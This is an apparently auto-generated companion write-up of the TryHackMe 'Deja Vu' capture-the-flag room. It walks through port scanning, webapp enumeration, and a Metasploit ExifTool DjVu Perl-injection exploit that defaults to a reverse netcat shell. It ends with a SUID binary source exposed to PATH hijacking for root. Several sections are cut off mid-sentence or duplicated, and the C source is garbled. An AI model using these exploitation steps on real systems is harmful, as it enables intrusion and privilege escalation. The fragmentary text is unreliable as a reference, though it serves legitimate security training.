# Deja Vu

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FEDE6118EAE7F8B2`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Deja Vu.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Deja%20Vu.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

This room aims to teach: Exploring a webapp to discover potential vulnerabilities Exploiting a discovered vulnerability with Metasploit Privilege Escalation by PATH exploitation While this room is a walkthrough, some elements will rely on individual research and troubleshooting. Credit to Varg for the room icon, webapp logo, and design help throughout the webapp. Cute animal pictures sourced from the TryHackMe Discord community staff. Writeups in the format of a Penetration Testing Report are more than welcome. Other writeup formats will be accepted based on quality and novelty.

## Concept

Delving deeper After we've gained a basic familiarity with the site, we can start some more active enumeration. A directory brute force scan can help us discover content that's otherwise unreachable through normal browsing, like admin pages or old versions that haven't been removed. With admin pages leading to more application features that might not be hardened, or unmaintained code from outdated versions, we're more likely to find vulnerabilities. Run a gobuster scan with dirb's big.txt wordlist. What can you find? Other tools and wordlists are available. With an API driven webapp like this, we can see how the application retrieves data to make it dynamic. A great way to do this is Burp Su

## Objective

Reproduce the documented solution for Deja Vu and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Dog Pictures - Exploring a webapp
- Vulnerability Discovery
- Exploitation
- Exploitation (command 2)

## Tools

nmap, gobuster, dirb, nikto, burpsuite, wget, netcat, socat, python, file, exiftool, john, hydra, ltrace, git, dig

## Phases

### analysis: Dog Pictures - Exploring a webapp

Webapp Enumeration After our initial port scan, we find two open ports. As usual, SSH is not much use without credentials as it's up to date. This just leaves us with a web application to explore. From Nmap's service version detection, we know that the backend is built in Golang. This hopefully means dynamic content that we can explore. The first step in exploiting a webapp, like exploiting anything else, is reconnaissance. Exploring the webapp to discover functionality is critical for gaining a

**Expected:** ┌──(kali㉿kali)-[~/Downloads]
└─$ rustscan -a {target_ip} --ulimit 5000 -b 65535 -- -A 
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Please contribute more quotes to our GitHub https://github.com/rustscan/rustscan

[~] The config file is expected to be at "/home/kali/.rustscan.toml"
[~] Automatically increasing ulimit value to 5000.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open {target_ip}:22
Open {target_ip}:80
[~] Starting Script(s)
[>] Script to be run Some("nmap -vvv -p {{port}} {{ip}}")

[~] Starting Nmap 7.92 ( https://nmap.org ) at

### recon: Vulnerability Discovery

Delving deeper After we've gained a basic familiarity with the site, we can start some more active enumeration. A directory brute force scan can help us discover content that's otherwise unreachable through normal browsing, like admin pages or old versions that haven't been removed. With admin pages leading to more application features that might not be hardened, or unmaintained code from outdated versions, we're more likely to find vulnerabilities. Run a gobuster scan with dirb's big.txt wordli

Documented artifact:
async function getData(url = '') {
    // Default options are marked with *
    const response = await fetch(url, {
        method: 'GET', // *GET, POST, PUT, DELETE, etc.
        cache: 'no-cache', // *default, no-cache, reload, force-cache, only-if-cached
        credentials: 'same-origin', // include, *same-origin, omit
        redirect: 'follow', // manual, *follow, error
        referrerPolicy: 'no-referrer', // no-referrer, *client
    });
    return await response.json(); // parses JSON response into native JavaScript objects
}

async function loadDogImage() {
    const urlParams = new URLSearchParams(window.location.search);
    const dogDiv = document.querySelector("#dogPicDiv")
    const imageElem = document.createElement("img")
    imageElem.src = "/dog/get/"+urlParams.get("id")
    dogDiv.prepend(imageElem)
    const exifData = await getData("/dog/getexifdata/"+urlParams.get("id"))
    const captionTitleData = await getData("/dog/getmetadata/"+urlPara

**Expected:** output of the command is simply serialised into JSON and sent to the client.

### exploitation: Exploitation

Now that we've discovered a potential method of exploiting the box, we should try it! Turning our version disclosure into remote code execution massively increases the severity of the issue. Why is this exploit interesting? In the Microsoft ecosystem, there's a concept called "Patch Tuesday"; security patches for Microsoft products are often released on Tuesdays. Practically immediately after these patches are released, work begins on creating exploits for the vulnerabilities as many systems wil

Documented artifact:
-	230	# must protect unescaped "$" and "@" symbols, and "\" at end of string
-	231	$tok =~ s{\\(.)|([\$\@]|\\$)}{'\\'.($2 || $1)}sge;
-	232	# convert C escape sequences (allowed in quoted text)
-	233	$tok = eval qq{"$tok"};
+	230	# convert C escape sequences, allowed in quoted text
+	231	# (note: this only converts a few of them!)
+	232	my %esc = ( a => "\a", b => "\b", f => "\f", n => "\n",
+	233	r => "\r", t => "\t", '"' => '"', '\\' => '\\' );
+	234	$tok =~ s/\\(.)/$esc{$1}||'\\'.$1/egs;

**Expected:** msfconsole

msf6 > search exiftool

Matching Modules
================

   #  Name                                                      Disclosure Date  Rank       Check  Description
   -  ----                                                      ---------------  ----       -----  -----------
   0  exploit/unix/fileformat/exiftool_djvu_ant_perl_injection  2021-05-24       excellent  No     ExifTool DjVu ANT Perl injection

Interact with a module by name or index. For example info 0, use 0 or use exploit/unix/fileformat/exiftool_djvu_ant_perl_injection

msf6 > use 0
[*] No payload configured, defaulting to cmd/unix/reverse_netcat
msf6 exploit(unix/fileformat/exiftool_djvu_ant_perl_injection) > show options

Module options (exploit/unix/fileformat/exiftool_djvu_ant_perl_injection):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   FILENAME  msf.jpg          yes       Output file

Payload options (cmd/unix/reverse_netcat):

   Nam
...
┌──(kali㉿kali)-[~/Downloads]
└─$ searchsploit exiftool          
------------------------------------------------------------------------- ---------------------------------
 Exploit Title

### exploitation: Exploitation (command 2)

Now that we've discovered a potential method of exploiting the box, we should try it! Turning our version disclosure into remote code execution massively increases the severity of the issue. Why is this exploit interesting? In the Microsoft ecosystem, there's a concept called "Patch Tuesday"; security patches for Microsoft products are often released on Tuesdays. Practically immediately after these patches are released, work begins on creating exploits for the vulnerabilities as many systems wil

Documented artifact:
# must protect unescaped "$" and "@" symbols, and "\" at end of string
$tok =~ s{\\(.)|([\$\@]|\\$)}{'\\'.($2 || $1)}sge;

**Expected:** msfconsole

msf6 > search exiftool

Matching Modules
================

   #  Name                                                      Disclosure Date  Rank       Check  Description
   -  ----                                                      ---------------  ----       -----  -----------
   0  exploit/unix/fileformat/exiftool_djvu_ant_perl_injection  2021-05-24       excellent  No     ExifTool DjVu ANT Perl injection

Interact with a module by name or index. For example info 0, use 0 or use exploit/unix/fileformat/exiftool_djvu_ant_perl_injection

msf6 > use 0
[*] No payload configured, defaulting to cmd/unix/reverse_netcat
msf6 exploit(unix/fileformat/exiftool_djvu_ant_perl_injection) > show options

Module options (exploit/unix/fileformat/exiftool_djvu_ant_perl_injection):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   FILENAME  msf.jpg          yes       Output file

Payload options (cmd/unix/reverse_netcat):

   Nam
...
┌──(kali㉿kali)-[~/Downloads]
└─$ searchsploit exiftool          
------------------------------------------------------------------------- ---------------------------------
 Exploit Title

### privilege_escalation: Privilege Escalation - Enumeration and PATH Exploitation

Privesc Enumeration Now that we have code execution, our goal should be rooting the box. Fortunately, something should immediately catch your attention if you run ls -lah from the current working directory. A SUID binary! The presence of one of these in a home directory is quite unusual, but it looks like we have a file left by the server administrator to help manage the webserver. It also looks like we have the source code for this C program, very useful for exploiting it. A note on SELinux SEL

```text
serverManager.c - vi

           
#include 
#include 
#include 

int main(void)
{   
    setuid(0);
    setgid(0);
    printf(
        "Welcome to the DogPics server manager Version 1.0\n"
        "Please enter a choice:\n");
    int operation = 0;
    printf(
        "0 -\tGet server status\n"
        "1 -\tRestart server\n");
    while (operation  49) {
        operation = getchar();
        getchar();
        if (operation  49) {
            printf("Invalid choice.\n");
        }
    }
    operation = operation - 48;
    //printf("Choice was:\t%d\n",operation);
    switch (operation)
    {
    case 0:
        //printf("0\n");
        system("systemctl status --no-pager dogpics");
        break;
    case 1:
        system("sudo systemctl restart dogpics");
        break;
    default:
        break;
    }
}
```

**Expected:** Reverse Shell

           
[dogpics@dejavu ~]$ ./serverManager 
Welcome to the DogPics server manager Version 1.0
Please enter a choice:
0 -	Get server status
1 -	Restart server
0
● dogpics.service - Dog pictures
   Loaded: loaded (/etc/systemd/system/dogpics.service; enabled; vendor preset: disabled)
   Active: active (running) since Sat 2021-09-11 18:00:08 BST; 19min ago
 Main PID: 776 (webserver)
    Tasks: 7 (limit: 5971)
   Memory: 76.8M
   CGroup: /system.slice/dogpics.service
           └─776 /home/dogpics/webserver -p 80

Sep 11 18:00:08 dejavu systemd[1]: Started Dog pictures.
...
james@centos

           
[james@centos]$ ltrace -b -a 100 ./serverManager
setuid(0)                                                                                          = -1
setgid(0)                                                                                          = -1
puts("Welcome to the DogPics server ma"...Welcome to the DogPics server manager Version 1.0
Please enter a choice:
)                                                        = 73
puts("0 -\tGet server status\n1 -\tRestar"...0 -        Get server status
1 -     Restart server
)

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Deja Vu.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Deja%20Vu.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
